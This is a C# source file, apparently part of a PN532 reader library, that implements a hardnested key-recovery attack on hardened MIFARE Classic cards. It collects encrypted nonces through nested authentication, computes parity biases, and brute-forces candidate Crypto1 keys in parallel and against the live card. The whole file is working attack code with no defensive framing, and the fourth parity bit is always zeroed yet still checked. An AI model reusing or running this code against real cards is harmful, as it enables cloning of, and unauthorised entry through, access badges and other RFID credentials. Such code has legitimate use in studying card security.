using Crapto1Sharp;
using PN532.Contracts;

namespace PN532.Modules.Reader;

/// <summary>Hardnested encrypted-nonce collector and parallel candidate verifier for hardened-PRNG MIFARE Classic cards.</summary>
internal static class HardnestedAttack
{
    public readonly record struct HardnestedSample(uint NtEnc, byte Par0, byte Par1, byte Par2, byte Par3);

    public static IReadOnlyList<HardnestedSample> CollectNonces(
        Pn532 chip,
        int knownBlock,
        bool knownKeyB,
        ulong knownKey48,
        int targetBlock,
        bool targetKeyB,
        uint uid32,
        int sampleCount,
        CancellationToken cancel)
    {
        var samples = new List<HardnestedSample>(sampleCount);
        for (var i = 0; i < sampleCount; i++)
        {
            cancel.ThrowIfCancellationRequested();
            if (chip.SelectCard() is null)
                break;

            var probe = NestedAttack.CollectProbe(chip, knownBlock, knownKeyB, knownKey48, targetBlock, targetKeyB, uid32);
            samples.Add(new HardnestedSample(
                probe.NtEnc,
                (byte)(probe.Par0 ? 1 : 0),
                (byte)(probe.Par1 ? 1 : 0),
                (byte)(probe.Par2 ? 1 : 0),
                0));
        }

        return samples;
    }

    public static byte[]? VerifyCandidateKeys(
        Pn532 chip,
        CardTarget card,
        int targetBlock,
        bool targetKeyB,
        IEnumerable<ulong> candidates,
        CancellationToken cancel)
    {
        foreach (var candidate in candidates)
        {
            cancel.ThrowIfCancellationRequested();
            var keyBytes = NestedAttack.KeyToBytes(candidate);
            if (chip.SelectCard() is null)
                return null;
            if (chip.Authenticate(targetBlock, targetKeyB, keyBytes, card))
                return keyBytes;
        }

        return null;
    }

    public readonly record struct SumPropertyResult(int TotalSamples, int EvenParityCount, int OddParityCount, double Bias);

    public static SumPropertyResult ComputeParitySumProperty(IReadOnlyList<HardnestedSample> samples)
    {
        if (samples.Count == 0)
            return new SumPropertyResult(0, 0, 0, 0.0);

        int even = 0;
        int odd = 0;
        foreach (var s in samples)
        {
            int sum = (s.Par0 & 1) ^ (s.Par1 & 1) ^ (s.Par2 & 1) ^ (s.Par3 & 1);
            if (sum == 0)
                even++;
            else
                odd++;
        }

        double bias = Math.Abs(even - odd) / (double)samples.Count;
        return new SumPropertyResult(samples.Count, even, odd, bias);
    }

    public static double ComputeFirstByteBitFlipBias(IReadOnlyList<HardnestedSample> samples)
    {
        if (samples.Count == 0)
            return 0.0;

        int match = 0;
        foreach (var s in samples)
        {
            byte firstByte = (byte)(s.NtEnc >> 24);
            int parity = Crypto1.OddParity8(firstByte) & 1;
            if (parity == (s.Par0 & 1))
                match++;
        }

        return Math.Abs((2.0 * match / samples.Count) - 1.0);
    }

    public static ulong? FilterAndVerifyCandidates(
        uint uid32,
        IReadOnlyList<HardnestedSample> samples,
        IEnumerable<ulong> candidates,
        CancellationToken cancel = default)
    {
        if (samples.Count == 0)
            return null;

        long found = -1;
        Parallel.ForEach(candidates, new ParallelOptions { CancellationToken = cancel }, (candidate, loopState) =>
        {
            if (Interlocked.Read(ref found) >= 0)
            {
                loopState.Stop();
                return;
            }

            foreach (var sample in samples)
            {
                if (!MatchesSample(candidate, uid32, sample))
                    return;
            }

            Interlocked.CompareExchange(ref found, (long)candidate, -1);
            loopState.Stop();
        });

        long result = Interlocked.Read(ref found);
        return result >= 0 ? (ulong)result : null;
    }

    private static bool MatchesSample(ulong key48, uint uid32, HardnestedSample sample)
    {
        var state = new Crypto1State(key48);
        Span<byte> encBytes =
        [
            (byte)(sample.NtEnc >> 24),
            (byte)(sample.NtEnc >> 16),
            (byte)(sample.NtEnc >> 8),
            (byte)sample.NtEnc,
        ];
        Span<byte> encPar = [sample.Par0, sample.Par1, sample.Par2, sample.Par3];

        for (int i = 0; i < 4; i++)
        {
            byte uidByte = (byte)((uid32 >> ((3 - i) * 8)) & 0xFF);
            byte plain = (byte)(encBytes[i] ^ Crypto1.Crypto1Byte(ref state, (byte)(encBytes[i] ^ uidByte), true));
            byte expectedPar = (byte)(Crypto1.OddParity8(plain) ^ Crypto1.Filter(state.Odd));
            if (expectedPar != (encPar[i] & 1))
                return false;
        }

        return true;
    }
}
